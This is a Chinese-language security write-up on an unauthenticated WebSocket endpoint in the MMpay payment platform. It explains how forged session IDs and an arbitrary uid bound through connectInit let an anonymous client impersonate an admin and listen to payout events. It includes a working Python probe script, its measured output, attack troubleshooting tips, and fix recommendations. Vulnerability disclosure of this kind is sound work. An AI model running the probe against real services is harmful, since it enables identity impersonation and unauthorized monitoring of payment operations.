# MMpay dapi WebSocket 通知通道未鉴权（connectInit 任意 uid 绑定 + 事件流订阅）

## 概述

MMpay 支付平台的前端站与业务 API 分域：`<FRONT_HOST>` 为 Vite SPA（`/config.json` 的 `api` 字段给出 API 域），
业务 API `<API_HOST>` 除 HTTP REST 外还挂了一个自研 WebSocket 通知服务：

- 端点：`wss://<API_HOST>/websocket/`（**必须带结尾斜杠**）
- 协议：自研 JSON action，客户端帧形如
  `{"action":"<路径>","data":{...},"isResponse":true,"wss_request_id":"<随机串>"}`
- 服务端回帧形如 `{"action":"<原 action>/<结果>","data":{...},"wss_request_id":"<原样带回>"}`

该服务端在实际测试中**只实现了两个 action**：`/UserInfo/ping` 与 `/UserInfo/connectInit`。

## 漏洞成因

1. **session_id 不校验**：前端在本地随机生成 20 位字符串当 `session_id` 放进每条消息，服务端原样接受，
   不做「这个 session 是否真的登录过」的校验。
2. **connectInit 不校验身份归属**：服务端只读消息体里的 `uid` / `type`，就在内存里建立 `uid → conn` 映射，
   返回 `{"connId":<n>,"uid":"<你所填的 uid>"}`。不校验该 uid 是否属于当前连接、也没有任何签名/票据。
3. **握手不校验 Origin**：`Origin` 可任意（含空），跨站也能连。

结果：任何匿名者都能冒充任意用户（含 uid=1 的管理员/工作室账号）加入其通知组，被动接收该组广播的实时业务事件。

## 复现

### 0) 定位 API 域

```bash
curl -sk --noproxy '*' 'https://<FRONT_HOST>/config.json' -H 'User-Agent: Mozilla/5.0'
# {"api":"https://<API_HOST>", ...}
```

### 1) 裸握手（证明端点开放且不校验 Origin）

```http
GET /websocket/ HTTP/1.1
Host: <API_HOST>
Connection: Upgrade
Upgrade: websocket
Sec-WebSocket-Version: 13
Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==
Origin: https://<FRONT_HOST>
```
```http
HTTP/1.1 101 Switching Protocols
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Accept: s3pPLMBiTxaQ9kYGzzhZRbK+xOo=
```

判据：`101` + `Sec-WebSocket-Accept` 等于 `base64(sha1(key + "258EAFA5-E914-47DA-95CA-C5AB0DC85B11"))`。

### 2) 探针脚本 wsprobe.py

```python
#!/usr/bin/env python3
# 极简 MMpay WS 探针：ping 终局性 + connectInit 任意 uid 绑定 + 静置收事件
import json, random, string, ssl, sys, time
from websocket import create_connection

API_HOST = sys.argv[1] if len(sys.argv) > 1 else "dapi.example.com"
URL      = f"wss://{API_HOST}/websocket/"

def rnd(n):  return "".join(random.choices(string.ascii_lowercase + string.digits, k=n))
def frame(action, data):
    return json.dumps({"action": action, "data": data,
                       "isResponse": True, "wss_request_id": "req" + rnd(16)},
                      separators=(",", ":"))

# 注意：http_proxy_host=None 强制直连，否则 upgrade 常被代理吞掉
ws = create_connection(URL, timeout=20,
                       http_proxy_host=None,
                       header=["Origin: https://" + API_HOST],
                       sslopt={"cert_reqs": ssl.CERT_NONE})
print("[+] handshake ok:", URL)

# --- ① session_id 伪造：随机 20 位即可 ---
ws.send(frame("/UserInfo/ping", {"session_id": rnd(20)}))
print("[1] pong   ", ws.recv())

# --- ② 任意 uid 绑定（uid=1 通常是管理员） ---
ws.send(frame("/UserInfo/connectInit", {"uid": "1", "type": "kefuUser", "session_id": rnd(20)}))
print("[2] bind   ", ws.recv())

# --- ③ 静置，被动收集服务端推送 ---
ws.settimeout(90)
end = time.time() + 60
while time.time() < end:
    try:
        print("[3] event  ", ws.recv())
    except Exception:
        break
ws.close()
```

实测输出（本目标）：

```
[+] handshake ok: wss://<API_HOST>/websocket/
[1] pong    {"action":"/UserInfo/pong","data":{"timestamp":1794416022},"wss_request_id":"..."}
[2] bind    {"action":"/UserInfo/connectInit/success","data":{"connId":2004,"uid":"1"},"wss_request_id":"..."}
[3] event   {"action":"refreshCashPayoutListAdmin","data":null}
[3] event   {"action":"cash_payout_update","data":null}
```

多个 uid 并行测试（无任何凭证）：

| 发送 uid | 返回 |
|---|---|
| 1 | `{"connId":2004,"uid":"1"}` |
| 900001 | `{"connId":2005,"uid":"900001"}` |
| 900010 | `{"connId":2009,"uid":"900010"}` |

### 3) 判据

| 现象 | 结论 |
|---|---|
| pong 返回**服务端时间戳**而非回显你的 data | 服务端真的处理了请求，`session_id` 未被校验 |
| connectInit 返回 `success` + `connId` + 你填的 uid | 服务端建立了 uid→conn 映射，**无归属校验**（未认证冒充） |
| 静置后收到 `refreshCashPayoutListAdmin` / `cash_payout_update` | 该匿名连接已进入代付订单相关的管理端广播组 |
| 同一 uid 被多连接绑定各得不同 connId | 身份可被任意第三方重复占用 |

### 4) 影响边界（重要，别过度声称）

- **成立**：未认证冒充任意用户/工作室身份、旁听代付派单与订单列表刷新的实时事件流。
  可用于：判断后台是否有人在处理派单、推测业务节奏与在线运营时段；与 HTTP 侧未授权接口组合做时序关联。
- **不成立**：经 WS 创建代付订单 / 直接出金。
  实测发送 `{"action":"cash_payout_update","data":{"scene":"created_order","id":1,"payoutAmount":0.01,...}}`
  → 无回包，另一条并行连接也未收到广播；15 个候选 action 中仅 `/UserInfo/ping`、`/UserInfo/connectInit` 有响应。
  服务端根本没有建单 action，写操作仍走 HTTP REST，受中间件（本目标为 20009 / 300087 IP 白名单）约束。
- **注意**：观察到的推送 `data` 为 `null`，前端收到 action 后再用自己的登录态 HTTP 请求回源拉详情。
  因此本通道自身不一定直接吐金额/卡号，价值主要在「信号 + 身份冒充」，据实描述。

## 常见失败原因

1. **握手 400/404/426**：路径少了结尾斜杠（`/websocket` ≠ `/websocket/`）；或反代未开 `Upgrade`/`Connection`。
2. **101 后立即断开**：ws 库走了系统代理；或自签证书未加 `sslopt={"cert_reqs": ssl.CERT_NONE}`。
3. **收不到 pong**：`wss_request_id` 缺失/非字符串；`isResponse` 未设 true；action 少了前导 `/UserInfo/`。
4. **connectInit 无 success**：`type` 需为前端实际值（本例 `kefuUser`）；`session_id` 任意 20 位字母数字即可。
5. **绑定成功但长时间无事件**：这是纯推流通道，只有后台有人操作时才发帧。延长静置窗口或换多个 uid 试；
   本目标静置数十秒即收到事件。

## 修复建议

1. WS 握手阶段强制携带并校验登录票据（短时 token / 一次性 ticket），服务端从票据解析 uid，**不接受 body 里的 uid**。
2. `session_id` 改为服务端签发并与连接绑定，校验来源 IP/Origin。
3. 对 `/UserInfo/connectInit` 做 uid 归属校验，禁止同一 uid 被多连接静默绑定（或改为踢旧）。
4. 事件帧按订阅者权限过滤后再下发，不要依赖「前端收到后自己回源鉴权」。
